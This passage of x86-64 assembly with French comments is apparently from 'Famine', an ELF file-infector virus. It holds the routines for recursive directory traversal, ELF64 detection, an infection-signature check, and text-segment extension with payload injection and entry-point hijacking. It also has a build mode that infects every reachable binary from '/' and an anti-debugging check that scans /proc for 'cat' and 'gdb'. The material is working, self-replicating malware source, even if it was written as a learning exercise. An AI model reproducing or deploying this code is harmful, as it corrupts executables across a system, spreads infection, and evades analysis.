	pop r9
	pop r8
	pop rbx
	ret

; ========================================
; ft_strncmp3 - Comparer 3 caractères
; ========================================
; Compare les 3 premiers bytes de deux chaînes.
; Utile pour comparer rapidement des extensions de fichiers (.so, .ko, etc.)
;
; Paramètres:
;   rdi = pointeur vers la première chaîne
;   rsi = pointeur vers la deuxième chaîne
; Retour:
;   rax = 0 si les 3 premiers bytes sont identiques, 1 sinon
; ----------------------------------------
ft_strncmp3:
	push rbx                    ; Sauvegarder rbx
	mov ecx, 3                  ; Compter 3 caractères
.strncmp_loop:
	cmp ecx, 0                  ; Tous les caractères comparés ?
	je .strncmp_equal           ; Si oui, ils sont égaux
	mov al, [rdi]               ; Lire caractère de la 1ère chaîne
	mov bl, [rsi]               ; Lire caractère de la 2ème chaîne
	cmp al, bl                  ; Sont-ils identiques ?
	jne .strncmp_notequal       ; Si non, différents
	inc rdi                     ; Avancer dans la 1ère chaîne
	inc rsi                     ; Avancer dans la 2ème chaîne
	dec ecx                     ; Décrémenter le compteur
	jmp .strncmp_loop           ; Continuer
.strncmp_equal:
	xor rax, rax                ; rax = 0 (égal)
	pop rbx
	ret
.strncmp_notequal:
	mov rax, 1                  ; rax = 1 (différent)
	pop rbx
	ret

; ========================================
; build_child_path - Construire le chemin complet d'un fichier
; ========================================
; Construit un chemin de la forme: "dir/name\0"
; Exemple: dir="/tmp/test", name="file.txt" -> "/tmp/test/file.txt\0"
;
; Paramètres:
;   rdi = pointeur vers le chemin du répertoire (null-terminated)
;   rsi = pointeur vers le nom du fichier
;   rdx = longueur du nom du fichier
; Sortie:
;   pathbuf (variable globale) contient le chemin complet
; ----------------------------------------
build_child_path:
	push rbx
	push r12

	mov rbx, pathbuf
	mov r12, rdi       ; src = dir

.copy_dir_loop:
	mov al, [r12]
	mov [rbx], al
	inc rbx
	inc r12
	test al, al
	jnz .copy_dir_loop

	; remplace '\0' par '/'
	dec rbx
	mov byte [rbx], '/'
	inc rbx

	mov rcx, rdx       ; len(name)
	mov r12, rsi       ; src = name
.copy_name_loop:
	cmp rcx, 0
	je .done
	mov al, [r12]
	mov [rbx], al
	inc rbx
	inc r12
	dec rcx
	jmp .copy_name_loop

.done:
	mov byte [rbx], 0

	pop r12
	pop rbx
	ret


; ----------------------------------------
; ft_process_file(dir_path, name, name_len)
;   in : rdi = dir path (0-terminated)
;        rsi = file name
;        rdx = file name length
; ----------------------------------------
ft_process_file:
	push rbx
	push r12
	push r13

	; 1) pathbuf = dir + "/" + name ---------------------------------
	mov rbx, pathbuf        ; dest
	mov r12, rdi            ; src = dir_path
.copy_dir:
	mov al, [r12]
	mov [rbx], al
	inc rbx
	inc r12
	test al, al
	jnz .copy_dir

	; remplace le '\0' final par '/'
	dec rbx
	mov byte [rbx], '/'
	inc rbx

	; copier name (rdx octets)
	mov rcx, rdx
	mov r12, rsi
.copy_name:
	cmp rcx, 0
	je .after_name
	mov al, [r12]
	mov [rbx], al
	inc rbx
	inc r12
	dec rcx
	jmp .copy_name

.after_name:
	mov byte [rbx], 0           ; Terminer le chemin avec \0
	                            ; pathbuf contient maintenant: "dir/name\0"

	; ÉTAPE 2: Calculer la longueur du chemin complet construit
	mov rsi, pathbuf            ; rsi = pointeur vers pathbuf
	call ft_strlen0             ; Appeler ft_strlen0 (retourne longueur dans rdx)
	mov r13, rdx                ; r13 = longueur du chemin (sauvegardé pour plus tard)

	; ÉTAPE 3: Ouvrir le fichier en lecture seule pour vérification
	; On ouvre d'abord en RDONLY pour vérifier que c'est un ELF
	; (toujours possible même sans permissions d'écriture)
	mov rax, SYS_openat         ; syscall openat = 257
	mov rdi, -100               ; AT_FDCWD = répertoire courant
	mov rsi, pathbuf            ; rsi = chemin complet du fichier
	mov rdx, O_RDONLY           ; Flags: lecture seule
	mov r10, 0                  ; mode (ignoré)
	syscall

	cmp rax, 0                  ; Vérifier si l'ouverture a réussi
	jl .return                  ; Si échec, impossible d'accéder au fichier

	mov r12, rax                ; r12 = file descriptor (lecture seule)

	; ÉTAPE 4: Lire l'en-tête ELF (64 bytes)
	mov rax, SYS_read           ; syscall read = 0
	mov rdi, r12                ; rdi = fd
	mov rsi, elf_hdr            ; rsi = buffer pour l'en-tête (variable globale)
	mov rdx, 64                 ; rdx = 64 bytes (taille ELF header)
	syscall

	cmp rax, 16                 ; A-t-on lu au moins 16 bytes ?
	jl .not_elf_ro              ; Si non, fichier trop petit pour être ELF

	; ÉTAPE 5: Vérifier le magic number ELF
	; Format ELF commence par: 0x7F 'E' 'L' 'F'
	mov rsi, elf_hdr            ; rsi = pointeur vers l'en-tête
	cmp byte [rsi + 0], 0x7F    ; 1er byte = 0x7F ?
	jne .not_elf_ro
	cmp byte [rsi + 1], 'E'
	jne .not_elf_ro
	cmp byte [rsi + 2], 'L'
	jne .not_elf_ro
	cmp byte [rsi + 3], 'F'
	jne .not_elf_ro
	cmp byte [rsi + 4], 2       ; ELFCLASS64
	jne .not_elf_ro

	; --- ici : c'est un ELF64 ---
	; Debug: afficher "ELF64: path"
	mov rdi, 1
	mov rsi, elf_msg
	mov rdx, elf_msg_len
	call ft_putstr

	mov rdi, 1
	mov rsi, pathbuf
	mov rdx, r13
	call ft_putstr

	mov rdi, 1
	mov rsi, nl
	mov rdx, 1
	call ft_putstr

	; Fermer le file descriptor en lecture seule (on a fini de vérifier)
	mov rax, SYS_close          ; syscall close = 3
	mov rdi, r12                ; rdi = fd_ro
	syscall

	; ÉTAPE 6: Tenter d'ouvrir en lecture/écriture pour infection
	; Si on n'a pas les droits d'écriture, on ne pourra pas infecter
	mov rax, SYS_openat         ; syscall openat = 257
	mov rdi, -100               ; AT_FDCWD
	mov rsi, pathbuf            ; rsi = chemin du fichier
	mov rdx, O_RDWR             ; Flags: lecture ET écriture
	mov r10, 0                  ; mode
	syscall

	cmp rax, 0                  ; Vérifier si l'ouverture a réussi
	jl .return                  ; Si échec, pas de droits -> skip ce fichier
	mov r12, rax                ; r12 = fd_rw (file descriptor en R/W)

	; ÉTAPE 7: Vérifier si le fichier est déjà infecté
	; Méthode: chercher la chaîne unique "(c)oded by hulefevr" dans le fichier
	; On lit le fichier par blocs de 8KB jusqu'à trouver la signature ou EOF
	
	; Revenir au début du fichier
	mov rax, SYS_lseek          ; syscall lseek = 8
	mov rdi, r12                ; rdi = fd
	xor rsi, rsi                ; rsi = 0 (début)
	mov rdx, SEEK_SET           ; rdx = SEEK_SET
	syscall

	; Boucle de lecture par blocs
	mov r14, 0                  ; r14 = offset de lecture courant

.read_block_loop:
	; Lire un bloc de 8KB
	mov rax, SYS_read           ; syscall read = 0
	mov rdi, r12                ; rdi = fd
	mov rsi, compressed_buf     ; rsi = buffer de 8KB
	mov rdx, 8192               ; rdx = lire 8KB max
	syscall

	cmp rax, 0                  ; EOF atteint?
	jle .do_infect              ; Oui -> signature non trouvée

	; Chercher "(c)oded by hulefevr" dans ce bloc
	mov rcx, rax                ; rcx = bytes lus dans ce bloc
	cmp rcx, 19                 ; Au moins 19 bytes?
	jl .do_infect               ; Non, fichier trop petit
	
	sub rcx, 18                 ; rcx = positions possibles dans ce bloc
	mov rsi, compressed_buf     ; rsi = début du bloc

.check_block_loop:
	; Comparer les 19 caractères
	cmp byte [rsi], '('
	jne .check_block_next
	cmp byte [rsi+1], 'c'
	jne .check_block_next
	cmp byte [rsi+2], ')'
	jne .check_block_next
	cmp byte [rsi+3], 'o'
	jne .check_block_next
	cmp byte [rsi+4], 'd'
	jne .check_block_next
	cmp byte [rsi+5], 'e'
	jne .check_block_next
	cmp byte [rsi+6], 'd'
	jne .check_block_next
	cmp byte [rsi+7], ' '
	jne .check_block_next
	cmp byte [rsi+8], 'b'
	jne .check_block_next
	cmp byte [rsi+9], 'y'
	jne .check_block_next
	cmp byte [rsi+10], ' '
	jne .check_block_next
	cmp byte [rsi+11], 'h'
	jne .check_block_next
	cmp byte [rsi+12], 'u'
	jne .check_block_next
	cmp byte [rsi+13], 'l'
	jne .check_block_next
	cmp byte [rsi+14], 'e'
	jne .check_block_next
	cmp byte [rsi+15], 'f'
	jne .check_block_next
	cmp byte [rsi+16], 'e'
	jne .check_block_next
	cmp byte [rsi+17], 'v'
	jne .check_block_next
	cmp byte [rsi+18], 'r'
	jne .check_block_next
	
	; Signature trouvée! Fichier déjà infecté
	jmp .already_infected

.check_block_next:
	inc rsi
	dec rcx
	jnz .check_block_loop

	; Signature non trouvée dans ce bloc, lire le bloc suivant
	; Mais d'abord, vérifier qu'on n'a pas lu trop de blocs (limite à 128KB)
	add r14, 8192
	cmp r14, 131072             ; 128KB = 131072 bytes
	jge .do_infect              ; Limite atteinte, considérer comme non infecté
	jmp .read_block_loop        ; Lire le bloc suivant

.already_infected:
	; Le fichier est déjà infecté, ne rien faire
	mov rdi, 1
	mov rsi, already_infected_msg
	mov rdx, already_infected_msg_len
	call ft_putstr
	
	mov rdi, 1
	mov rsi, pathbuf
	mov rdx, r13
	call ft_putstr
	
	mov rdi, 1
	mov rsi, nl
	mov rdx, 1
	call ft_putstr
	jmp .close_fd_rw            ; Fermer et sortir

.do_infect:
	; ÉTAPE 8: Lancer l'infection effective du fichier
	; --- Infection avec technique padding cave (recherche d'espaces vides) ---
	
	; 1) Relire l'en-tête ELF complet
	mov rax, SYS_lseek          ; Revenir au début
	mov rdi, r12                ; rdi = fd
	mov rsi, 0                  ; rsi = offset 0
	mov rdx, SEEK_SET           ; rdx = SEEK_SET
	syscall
	
	mov rax, SYS_read           ; Lire l'en-tête
	mov rdi, r12                ; rdi = fd
	mov rsi, elf_hdr            ; rsi = buffer
	mov rdx, 64                 ; rdx = 64 bytes
	syscall
	
	; Sauvegarder l'entry point original
	mov rbx, [elf_hdr + 24]     ; rbx = original entry point
	
	; 2) Lire les Program Headers
	mov r14, [elf_hdr + 0x20]   ; e_phoff
	movzx r15, word [elf_hdr + 0x38]  ; e_phnum
	
	; Se positionner aux program headers
	mov rax, SYS_lseek
	mov rdi, r12
	mov rsi, r14
	mov rdx, SEEK_SET
	syscall
	
	; Calculer taille: e_phnum * PHDR_SIZE
	mov rax, r15
	imul rax, PHDR_SIZE
	mov r8, rax
	
	; Lire les program headers
	mov rax, SYS_read
	mov rdi, r12
	mov rsi, phdr_buf
	mov rdx, r8
	syscall
	
	; 3) Chercher le premier segment PT_LOAD exécutable (segment TEXT)
	xor rcx, rcx
	mov r9, phdr_buf
	
.find_text_segment:
	cmp rcx, r15
	jge .no_text_segment
	
	; Vérifier p_type == PT_LOAD
	cmp dword [r9], PT_LOAD
	jne .next_phdr
	
	; Vérifier p_flags & PF_X (exécutable)
	mov eax, [r9 + 4]
	test eax, PF_X
	jz .next_phdr
	
	; Segment TEXT trouvé ! On va l'étendre
	jmp .extend_text_segment
	
.next_phdr:
	add r9, PHDR_SIZE
	inc rcx
	jmp .find_text_segment
	
.extend_text_segment:
	; r9 = pointeur vers le segment TEXT
	; Lire p_offset, p_filesz, p_vaddr
	mov r10, [r9 + 0x08]        ; p_offset
	mov r11, [r9 + 0x20]        ; p_filesz
	mov r15, r11                ; r15 = ancien filesz
	add r15, r10                ; r15 = offset où injecter (fin du segment)
	
	; Calculer la nouvelle vaddr d'injection
	mov rax, [r9 + 0x10]        ; p_vaddr
	add rax, r11                ; vaddr + filesz = adresse virtuelle d'injection
	mov r14, rax                ; r14 = nouvelle entry vaddr
	
	; Augmenter p_filesz et p_memsz pour le PAYLOAD VIRAL COMPLET
	mov rax, viral_payload_size
	add [r9 + 0x20], rax        ; p_filesz += viral_payload_size
	add [r9 + 0x28], rax        ; p_memsz += viral_payload_size
	
	; Réécrire les program headers modifiés
	mov rax, SYS_lseek
	mov rdi, r12
	push r14                    ; Sauver la vaddr
	mov rsi, [elf_hdr + 0x20]   ; e_phoff
	mov rdx, SEEK_SET
	syscall
	
	mov rax, SYS_write
	mov rdi, r12
	mov rsi, phdr_buf
	mov rdx, r8                 ; taille des program headers
	syscall
	
	pop r14                     ; Récupérer la vaddr
	
	; 4) Copier le payload viral complet
	mov rcx, viral_payload_size
	lea rsi, [rel viral_payload_start]
	mov rdi, compressed_buf
	rep movsb
	
	; 5) Patcher l'offset relatif du jmp final dans viral_entry
	; L'offset est à: (viral_entry.jmp_to_original - viral_entry + 1)
	mov rax, rbx                ; rax = entry original
	sub rax, r14                ; rax = entry_original - nouvelle_entry
	sub rax, (viral_entry.jmp_to_original - viral_entry + 5)
	mov [compressed_buf + (viral_entry.jmp_to_original - viral_entry + 1)], eax
	
	; 6) Écrire le payload viral à la fin du segment TEXT
	mov rax, SYS_lseek
	mov rdi, r12
	mov rsi, r15                ; offset d'injection
	mov rdx, SEEK_SET
	syscall
	
	mov rax, SYS_write
	mov rdi, r12
	mov rsi, compressed_buf
	mov rdx, viral_payload_size
	syscall
	
	; 6) Modifier l'entry point (pas besoin d'ajouter signature - elle est dans le payload)
	mov [elf_hdr + 24], r14     ; nouveau entry = adresse virtuelle d'injection
	
	; Réécrire l'en-tête ELF
	mov rax, SYS_lseek
	mov rdi, r12
	xor rsi, rsi
	mov rdx, SEEK_SET
	syscall
	
	mov rax, SYS_write
	mov rdi, r12
	mov rsi, elf_hdr
	mov rdx, 64
	syscall
	
	; Debug [PACKED] path
	mov rdi, 1
	mov rsi, packed_msg
	mov rdx, packed_msg_len
	call ft_putstr
	
	mov rdi, 1
	mov rsi, pathbuf
	mov rdx, r13
	call ft_putstr
	
	mov rdi, 1
	mov rsi, nl
	mov rdx, 1
	call ft_putstr
	jmp .close_fd_rw
	
.no_text_segment:
	; Pas de segment TEXT trouvé, on abandonne
	; (fallback silencieux)

.close_fd_rw:
	mov rax, SYS_close
	mov rdi, r12
	syscall
	jmp .return

; --- cas NOT ELF avec fd_ro --------------------------------------
.not_elf_ro:
	mov rdi, 1
	mov rsi, not_elf_msg
	mov rdx, not_elf_msg_len
	call ft_putstr

	mov rdi, 1
	mov rsi, pathbuf
	mov rdx, r13
	call ft_putstr

	mov rdi, 1
	mov rsi, nl
	mov rdx, 1
	call ft_putstr

	; fermer fd_ro
	mov rax, SYS_close
	mov rdi, r12
	syscall

.return:
	pop r13
	pop r12
	pop rbx
	ret

; ----------------------------------------
; ft_process_dir(path)
;   in : rdi = pointer vers string path (0-terminée)
; ----------------------------------------
ft_process_dir:
	push rbx
	push r8
	push r9
	push r12
	push r13
	push r14
	push r15

	; allouer un buffer local pour getdents64 (4096 octets)
	sub rsp, DIRBUF_SIZE
	mov r14, rsp            ; r14 = adresse du buffer local pour getdents64

	mov r15, rdi            ; r15 = chemin du répertoire courant

	; openat(AT_FDCWD, path, O_RDONLY | O_DIRECTORY, 0)
	mov rax, SYS_openat
	mov rdi, -100           ; AT_FDCWD
	mov rsi, r15            ; path
	mov rdx, O_RDONLY | O_DIRECTORY
	mov r10, 0
	syscall

	cmp rax, 0
	jl .error_open

	mov r12, rax            ; fd du répertoire

	; message "Directory opened successfully"
	mov rdi, 1
	mov rsi, success_msg
	mov rdx, success_msg_len
	call ft_putstr

.read_loop:
	; getdents64(fd, r14, DIRBUF_SIZE)
	mov rax, SYS_getdents64
	mov rdi, r12
	mov rsi, r14            ; utiliser le buffer local
	mov rdx, DIRBUF_SIZE
	syscall

	cmp rax, 0
	je .done_reading        ; 0 => fin du répertoire
	jl .error_open          ; <0 => erreur

	mov r8, r14             ; r8 = ptr courant (buffer local)
	lea r9, [r14 + rax]     ; r9 = fin du buffer

.entry_loop:
	cmp r8, r9
	jge .read_loop          ; si on a épuisé le buffer -> relire

	; d_reclen à offset 16 (2 octets)
	movzx ecx, word [r8 + 16]
	mov   r10, rcx          ; r10 = d_reclen (au lieu de r14!)
	test  r10, r10
	jz .read_loop           ; si d_reclen = 0, relire (au lieu de .done_reading)

	; d_name à offset 19
	lea rsi, [r8 + 19]      ; rsi = d_name

	; longueur du d_name -> rdx
	call ft_strlen0         ; out: rdx = len(d_name)

	; ignorer les noms vides
	test rdx, rdx
	jz .next_entry

	; filtrer "." et ".."
	mov al, [rsi]           ; premier caractère
	cmp al, '.'
	jne .name_ok

	cmp rdx, 1
	je .next_entry          ; "."
	cmp byte [rsi + 1], '.'
	jne .name_ok
	cmp rdx, 2
	je .next_entry          ; ".."

.name_ok:
	; sauvegarder pointeur & longueur du nom
	mov rbx, rsi            ; rbx = d_name
	mov r13, rdx            ; r13 = len(d_name)

	; lire d_type à offset 18
	mov al, [r8 + 18]

	; si directory (DT_DIR = 4)
	cmp al, 4
	je .is_dir

	; si regular file (DT_REG = 8)
	cmp al, 8
	je .is_reg

	; si DT_UNKNOWN (0), on essaie quand même de le traiter comme un fichier
	cmp al, 0
	je .is_reg

	; autre type (lien, socket, etc.) -> ignore
	jmp .next_entry

.is_dir:
%ifdef FSOCIETY
	; En mode FSOCIETY on veut éviter de descendre dans /proc
	; Si on est dans "/" et le nom est "proc", on skip
	mov rsi, r15
	call ft_strlen0         ; rdx = len(path courant)

	cmp rdx, 1
	jne .do_recurse_dir
	cmp byte [r15], '/'
	jne .do_recurse_dir

	; ici path courant == "/"
	; vérifier si d_name == "proc"
	cmp r13, 4
	jne .do_recurse_dir

	mov eax, dword [rbx]    ; lire 4 octets du nom
	cmp eax, 'corp'         ; "proc" en little-endian
	je .next_entry          ; ne pas descendre dans /proc
.do_recurse_dir:
%endif
	; construire chemin enfant dans pathbuf = parent "/" d_name
	mov rdi, r15            ; dir path
	mov rsi, rbx            ; d_name
	mov rdx, r13            ; len(d_name)
	call build_child_path   ; pathbuf = "<dir>/<name>"

	; sauvegarder pathbuf sur la pile avant la récursion
	sub rsp, 512
	mov r11, rsp            ; sauvegarder l'adresse du buffer sur la pile dans r11
	mov rdi, rsp
	mov rsi, pathbuf
	mov rcx, 512
	rep movsb               ; copier pathbuf vers la pile

	; Sauvegarder r10 dans un registre callee-saved ou sur la pile AVANT la boucle
	; Mais ici on est DANS la boucle, donc on doit utiliser un registre.
	; r8 et r9 sont déjà utilisés. r14 = buffer, r15 = dir_path.
	; rbx = d_name, r13 = len(d_name), r12 = fd.
	; On peut temporairement sauvegarder r10 quelque part...
	; Le plus simple : utiliser la pile MAIS s'assurer de toujours dépiler.
	
	; MAIS ATTENTION : si on fait push puis qu'on saute à .read_loop puis .done_reading,
	; on ne dépliera jamais !
	; Solution : sauvegarder r10 dans un emplacement mémoire temporaire
	mov [rel saved_r10], r10
	
	; récursion sur le sous-répertoire (le chemin est maintenant sur la pile à r11)
	mov rdi, r11
	call ft_process_dir
	
	; restaurer r10
	mov r10, [rel saved_r10]

	; restaurer rsp (ignorer le buffer sur la pile)
	add rsp, 512

	jmp .next_entry

.is_reg:
	; fichier régulier : on appelle ft_process_file(dir, name, len)
	; Sauvegarder les registres de boucle que ft_process_file peut écraser
	mov [rel saved_r10], r10    ; sauvegarder d_reclen
	push r8                     ; sauvegarder ptr courant
	push r9                      ; sauvegarder ptr fin
	push r14                    ; sauvegarder buffer pointer (ft_process_file écrase r14!)
	push r15                    ; sauvegarder dir_path (ft_process_file écrase r15!)
	
	mov rdi, r15            ; dir path
	mov rsi, rbx            ; file name
	mov rdx, r13            ; len(name)
	call ft_process_file
	
	pop r15                     ; restaurer dir_path
	pop r14                     ; restaurer buffer pointer
	pop r9                      ; restaurer ptr fin
	pop r8                      ; restaurer ptr courant
	mov r10, [rel saved_r10]    ; restaurer d_reclen
	jmp .next_entry

.next_entry:
	; Passer à l'entrée suivante dans le buffer getdents64
	add r8, r10             ; r8 += d_reclen (avancer de la taille de cette entrée)
	                        ; r10 contient d_reclen lu précédemment
	jmp .entry_loop         ; Continuer avec l'entrée suivante

.done_reading:
	; Terminé de lire toutes les entrées du répertoire
	; Fermer le file descriptor du répertoire
	mov rax, SYS_close      ; syscall close = 3
	mov rdi, r12            ; rdi = fd du répertoire
	syscall

	; Nettoyer la pile et restaurer les registres
	add rsp, DIRBUF_SIZE    ; Libérer le buffer local (4096 bytes)

	pop r15                 ; Restaurer tous les registres sauvegardés
	pop r14
	pop r13
	pop r12
	pop r9
	pop r8
	pop rbx
	ret                     ; Retourner à l'appelant

.error_open:
	; Gestion d'erreur: impossible d'ouvrir le répertoire
	; Causes possibles: permissions insuffisantes, répertoire inexistant, etc.
	; On ignore silencieusement et on continue (comportement furtif)
	add rsp, DIRBUF_SIZE    ; Libérer le buffer local même en cas d'erreur

	pop r15                 ; Restaurer les registres
	pop r14
	pop r13
	pop r12
	pop r9
	pop r8
	pop rbx
	ret                     ; Retourner sans faire d'infection

; ========================================
; ft_check_debuggers - Anti-debug et anti-analysis
; ========================================
; Fonction de protection qui détecte si des outils d'analyse sont actifs.
; Parcourt /proc pour détecter les processus "cat" ou "gdb".
;
; Fonctionnement:
;   1. Ouvre le répertoire /proc (contient les infos sur tous les processus)
;   2. Lit chaque entrée (répertoires nommés par PID)
;   3. Pour chaque PID, lit /proc/<PID>/comm (nom du processus)
;   4. Compare avec "cat" et "gdb"
;   5. Si détecté: affiche un message et quitte le programme
;
; Raison:
;   - "cat" : souvent utilisé pour lire le binaire ou les fichiers infectés
;   - "gdb" : débogueur qui permet d'analyser le comportement du virus
;
; Note: Cette fonction est actuellement commentée dans _start
; ----------------------------------------
ft_check_debuggers:
	; Sauvegarder les registres
	push rbx
	push r12
	push r13
	push r14
	push r15

	; Ouvrir le répertoire /proc
	mov rax, SYS_openat     ; syscall openat = 257
	mov rdi, -100           ; AT_FDCWD
	mov rsi, proc_path      ; "/proc"
	mov rdx, O_RDONLY       ; Lecture seule
	mov r10, 0
	syscall

	cmp rax, 0              ; Vérifier si l'ouverture a réussi
	jl .done                ; Si échec, abandonner (pas d'anti-debug)
	mov r12, rax            ; r12 = fd du répertoire /proc

.read_proc:
	; Lire les entrées de /proc avec getdents64
	mov rax, SYS_getdents64 ; syscall getdents64 = 217
	mov rdi, r12            ; rdi = fd de /proc
	mov rsi, dirbuf         ; rsi = buffer pour les résultats
	mov rdx, DIRBUF_SIZE    ; rdx = taille du buffer (4096)
	syscall

	cmp rax, 0              ; Vérifier combien de bytes lus
	je .close_proc          ; Si 0, terminé
	jl .close_proc          ; Si < 0, erreur

	; Préparer la boucle de traitement
	mov r8, dirbuf          ; r8 = pointeur vers la première entrée
	lea r9, [dirbuf + rax]  ; r9 = pointeur vers la fin des données

.proc_entry_loop:
	; Boucle sur chaque entrée dans le buffer
	cmp r8, r9              ; Avons-nous traité toutes les entrées ?
	jge .read_proc          ; Si oui, lire le prochain batch

	movzx r14, word [r8 + 16]  ; r14 = d_reclen (taille de cette entrée)
	test r14, r14           ; Vérifier que la taille est valide
	jz .close_proc          ; Si 0, quelque chose ne va pas

	lea rsi, [r8 + 19]      ; rsi = d_name (nom du fichier/répertoire)
	                        ; Dans /proc, d_name est un PID (ex: "1234")
	mov r13, rsi            ; r13 = pointeur pour parcourir d_name

; Vérifier que d_name contient uniquement des chiffres (= PID valide)
.is_digit_loop:
	mov al, [r13]           ; Lire un caractère
	test al, al             ; Est-ce le \0 final ?
	je .pid_ok              ; Si oui, c'est un PID valide
	cmp al, '0'             ; Est-ce un chiffre ?
	jb .next_proc_entry     ; Si < '0', pas un chiffre -> skip
	cmp al, '9'             ; Est-ce un chiffre ?
	ja .next_proc_entry     ; Si > '9', pas un chiffre -> skip
	inc r13                 ; Avancer au caractère suivant
	jmp .is_digit_loop      ; Continuer la vérification

.pid_ok:
	; C'est un PID valide (que des chiffres)
	; Construire le chemin: "/proc/" + PID + "/comm"
	; Le fichier /proc/<PID>/comm contient le nom du processus
	mov rbx, pathbuf        ; rbx = pointeur vers le buffer de destination
	mov r11, proc_path      ; r11 = "/proc"

; Copier "/proc" dans pathbuf
.copy_proc_path:
	mov al, [r11]           ; Lire un caractère de "/proc"
	mov [rbx], al           ; L'écrire dans pathbuf
	inc rbx                 ; Avancer destination
	inc r11                 ; Avancer source
	test al, al             ; Est-ce le \0 ?
	jnz .copy_proc_path     ; Si non, continuer

	; Remplacer le \0 par / pour continuer la construction
	dec rbx                 ; Revenir sur le \0
	mov byte [rbx], '/'     ; Le remplacer par /
	inc rbx                 ; Avancer

	; Copier le PID (ex: "1234")
	mov r13, rsi            ; r13 = d_name (PID)
.copy_pid:
	mov al, [r13]           ; Lire un chiffre du PID
	test al, al             ; Est-ce le \0 ?
	je .after_pid           ; Si oui, terminé
	mov [rbx], al           ; L'écrire
	inc rbx                 ; Avancer
	inc r13                 ; Avancer
	jmp .copy_pid           ; Continuer

.after_pid:
	; Ajouter "/comm" à la fin
	mov byte [rbx], '/'     ; Ajouter /
	inc rbx

	mov r11, comm_str       ; r11 = "comm"
.copy_comm:
	mov al, [r11]           ; Copier "comm" caractère par caractère
	mov [rbx], al
	inc rbx
	inc r11
	test al, al             ; \0 final ?
	jnz .copy_comm          ; Continuer
	; Maintenant pathbuf contient: "/proc/<PID>/comm\0"

	; Ouvrir le fichier /proc/<PID>/comm
	mov rax, SYS_openat     ; syscall openat = 257
	mov rdi, -100           ; AT_FDCWD
	mov rsi, pathbuf        ; Chemin: "/proc/<PID>/comm"
	mov rdx, O_RDONLY       ; Lecture seule
	mov r10, 0
	syscall

	cmp rax, 0              ; Vérifier si l'ouverture a réussi
	jl .next_proc_entry     ; Si échec, passer au processus suivant

	mov r15, rax            ; r15 = fd du fichier comm

	; Lire le nom du processus (max 16 bytes)
	mov rax, SYS_read       ; syscall read = 0
	mov rdi, r15            ; rdi = fd
	mov rsi, elf_hdr        ; rsi = buffer (on réutilise elf_hdr)
	mov rdx, 16             ; Lire jusqu'à 16 caractères
	syscall

	cmp rax, 3              ; A-t-on lu au moins 3 bytes ?
	jl .close_comm          ; Si non, nom trop court pour être "cat" ou "gdb"

	; Comparer avec "cat" (3 caractères)
	mov rdi, cat_name       ; rdi = "cat"
	mov rsi, elf_hdr        ; rsi = nom du processus lu
	mov rcx, 3              ; Comparer 3 caractères
	call ft_strncmp3        ; Appeler la fonction de comparaison
	cmp rax, 0              ; rax = 0 si égal
	je .found_forbidden_cat ; Si c'est "cat", bloquer l'infection!

	; Comparer avec "gdb" (3 caractères)
	mov rdi, gdb_name       ; rdi = "gdb"
	mov rsi, elf_hdr        ; rsi = nom du processus lu
	mov rcx, 3              ; Comparer 3 caractères
	call ft_strncmp3        ; Appeler la fonction de comparaison
	cmp rax, 0              ; rax = 0 si égal
	je .found_forbidden_gdb ; Si c'est "gdb", bloquer l'infection!

.close_comm:
	mov rax, SYS_close
	mov rdi, r15
	syscall

.next_proc_entry:
	add r8, r14
	jmp .proc_entry_loop

.found_forbidden_cat:
	mov rax, SYS_close
	mov rdi, r15
	syscall
	jmp .block_infection_cat

.found_forbidden_gdb:
	mov rax, SYS_close
	mov rdi, r15
	syscall
	jmp .block_infection_gdb

.close_proc:
	mov rax, SYS_close
	mov rdi, r12
	syscall

.done:
	pop r15
	pop r14
	pop r13
	pop r12
	pop rbx
	ret

.block_infection_cat:
	; "cat" détecté! Bloquer l'infection pour éviter l'analyse
	; Fermer le fd de /proc
	mov rax, SYS_close      ; syscall close = 3
	mov rdi, r12            ; rdi = fd de /proc
	syscall

	; Afficher un message d'avertissement
	; "Famine: infection blocked ("
	mov rdi, 1              ; stdout
	mov rsi, forbidden_msg  ; "Famine: infection blocked ("
	mov rdx, forbidden_msg_len
	call ft_putstr

	; Afficher "cat"
	mov rdi, 1              ; stdout
	mov rsi, cat_name       ; "cat"
	mov rdx, 3
	call ft_putstr

	; Afficher ") is running\n"
	mov rdi, 1              ; stdout
	mov rsi, forbidden_end  ; ") is running\n"
	mov rdx, forbidden_end_len
	call ft_putstr

	; Quitter le programme proprement (code 0 = succès)
	EXIT 0                  ; Ne pas infecter si un outil d'analyse est actif

.block_infection_gdb:
	; "gdb" détecté! Bloquer l'infection pour éviter le débogage
	; Fermer le fd de /proc
	mov rax, SYS_close      ; syscall close = 3
	mov rdi, r12            ; rdi = fd de /proc
	syscall

	; Afficher un message d'avertissement
	; "Famine: infection blocked ("
	mov rdi, 1              ; stdout
	mov rsi, forbidden_msg  ; "Famine: infection blocked ("
	mov rdx, forbidden_msg_len
	call ft_putstr

	; Afficher "gdb"
	mov rdi, 1              ; stdout
	mov rsi, gdb_name       ; "gdb"
	mov rdx, 3
	call ft_putstr

	; Afficher ") is running\n"
	mov rdi, 1              ; stdout
	mov rsi, forbidden_end  ; ") is running\n"
	mov rdx, forbidden_end_len
	call ft_putstr

	; Quitter le programme proprement (code 0 = succès)
	EXIT 0                  ; Protection anti-debug activée

; ========================================
; _start - Point d'entrée du programme principal
; ========================================
; C'est la fonction appelée au lancement de Famine (pas des binaires infectés).
;
; Modes de fonctionnement:
;   - Mode NORMAL (par défaut): Infecte /tmp/test et /tmp/test2
;   - Mode FSOCIETY (si compilé avec -D FSOCIETY): Infecte depuis la racine /
;
; ATTENTION: Mode FSOCIETY est EXTRÊMEMENT DANGEREUX!
; Il infectera TOUS les binaires accessibles sur le système.
; ----------------------------------------
_start:
	; ÉTAPE 1: Afficher le message de bienvenue
	%ifdef FSOCIETY
		; Mode fsociety activé (compilation: make FSOCIETY=1)
		mov rdi, 1              ; stdout
		mov rsi, hello_msg_fsociety  ; "Famine ELF injector [fsociety mode]"
		mov rdx, hello_msg_fsociety_len
	%else
		; Mode normal (compilation standard: make)
		mov rdi, 1              ; stdout
		mov rsi, hello_msg_normal    ; "Famine ELF injector"
		mov rdx, hello_msg_normal_len
	%endif
	call ft_putstr          ; Afficher le message

	; ÉTAPE 2: Vérifier les débogueurs (DÉSACTIVÉ par défaut)
	; Cette ligne est commentée car ft_check_debuggers bloque l'exécution
	; si cat ou gdb sont détectés. Décommenter pour activer la protection.
	; call ft_check_debuggers

	; ÉTAPE 3: Lancer l'infection selon le mode
	%ifdef FSOCIETY
		; MODE FSOCIETY: Infecter récursivement depuis la racine "/"
		; ⚠️  DANGER: Infectera potentiellement des milliers de binaires!
